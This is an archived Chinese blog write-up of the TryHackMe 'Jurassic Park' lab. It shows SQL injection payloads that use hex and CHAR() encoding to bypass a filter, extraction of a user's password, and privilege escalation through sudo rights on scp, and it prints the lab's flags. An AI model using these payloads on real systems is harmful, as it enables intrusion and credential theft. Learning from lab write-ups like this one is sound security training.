---
title: tryhackme靶场之Jurassic Park
author: enoch
blog_name: ENOCH-lyn Blog
blog_url: https://enoch.host/
source_url: https://enoch.host/archives/tryhackme-Jurassic-Park
published_at: '2025-05-13'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- wp
summary: nmap nmap一下，只发现22和80 sql 进入item.php似乎参数id能被注入 测试发现当id为123有内容，其他返回no result但是id=5会返回 Dennis, why have
license: 版权归原作者所有
content_hash: sha256:c6d057d2320af5b74b4eac511aa9b9c7e48116bcfca77b150fbf1ea9d7db5248
---

> **原文标题**：tryhackme靶场之Jurassic Park
> **作者 / 博客**：enoch（[ENOCH-lyn Blog](https://enoch.host/)）
> **原文链接**：<https://enoch.host/archives/tryhackme-Jurassic-Park>
> **发布日期**：2025-05-13 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

发表于
*2025-05-13*

更新于
*2025-05-
13*

作者
*ENOCH*

*9~11 分钟*
阅读

## **nmap**

nmap一下，只发现22和80

## **sql**

进入item.php似乎参数id能被注入

测试发现当id为123有内容，其他返回no result但是id=5会返回

`Dennis, why have you blocked these characters: ' # DROP - username @ ---- Is this our WAF now?`

基于这些waf猜测union也许可以

测试`?id=1 union select 1,2,3,4,5` 似乎能联注

测试发现2345行能会回显，但是这里一个即可 `1 union select 1,group_concat(column_name),3,4,5 from information_schema.columns where table_name=0x7573657273`

> 由于过滤了'，用16进制绕过

`id,username,password,USER,CURRENT_CONNECTIONS,TOTAL_CONNECTIONS`

`?id=1 union select 1,CHAR(117,115,101,114,110,97,109,101),3,password,5 from users`

密码`ih8dinos`

突然发现还要写题，于是从头走一遍

`?id=5%20union%20select%201,2,3,4,database()`

> park

`?id=1 union select 1,version(),3,4,5`

> 5.7.25-0ubuntu0.16.04.2 -> ubuntu 16.04

## **ssh**

用dennis用户，密码上面的登录进ssh

获取flag1

`b89f2d69c56b9981ac92dd267f`

全局查询有flag字样的拿到第二个flag

`/boot/grub/fonts/flagTwo.txt`

`96ccd6b429be8c9a4b501c7a0b117b0a`

检查`.bash_history`获取flag3

`b4973bbc9053807856ec815db25fb3f1`

顺便看到flag5的位置（题目没有flag4）

`/root/flag5.txt`

但是Permission denied

但是很奇怪，sudo cat不了但是bash历史告诉我能执行

因为有如下记录

`sudo scp /root/flag5.txt ben@10.8.0.6:~/`

这说明scp有特殊权限

查询发现scp相当于cp升级版，支持ssh连接，也可以像cp一样用

直接

`sudo scp /root/flag5.txt ./1`

> 2a7074e491fcacc7eeba97808dc5e2ec

至此，完成渗透

> 有一点点提权，但是不多，sql注入也挺简单
>
> 当个ctf题目写就行了，难度一般般

[tryhackme](/categories/tryhackme)

[wp](/tags/wp)

许可协议:
[CC BY 4.0](https://creativecommons.org/licenses/by/4.0/)

分享

### 相关文章

[5月 13, 2025

#### tryhackme靶场之Jurassic Park

nmap nmap一下，只发现22和80 sql 进入item.php似乎参数id能被注入 测试发现当id为123有内容，其他返回no result但是id=5会返回 Dennis, why have](/archives/tryhackme-Jurassic-Park)

[5月 7, 2025

#### tryhackme靶场之Rabbit Hole

最近买了tryhackme的会员，试着刷刷渗透靶场（虽说这个兔子洞不需要会员也能刷） 信息收集 nmap开扫 nmap -sC -sV -oN nmap/initial 10.10.192.187 -v 只开了两个端口，ssh和http http服务只有注册登](/archives/tryhackme-rabbit-hole)

[下一篇

parloo杯2025 wp](/archives/parloo-2025-wp)
[上一篇

御网杯2025 wp by ENOCH](/archives/hncsisc-2025-wp)
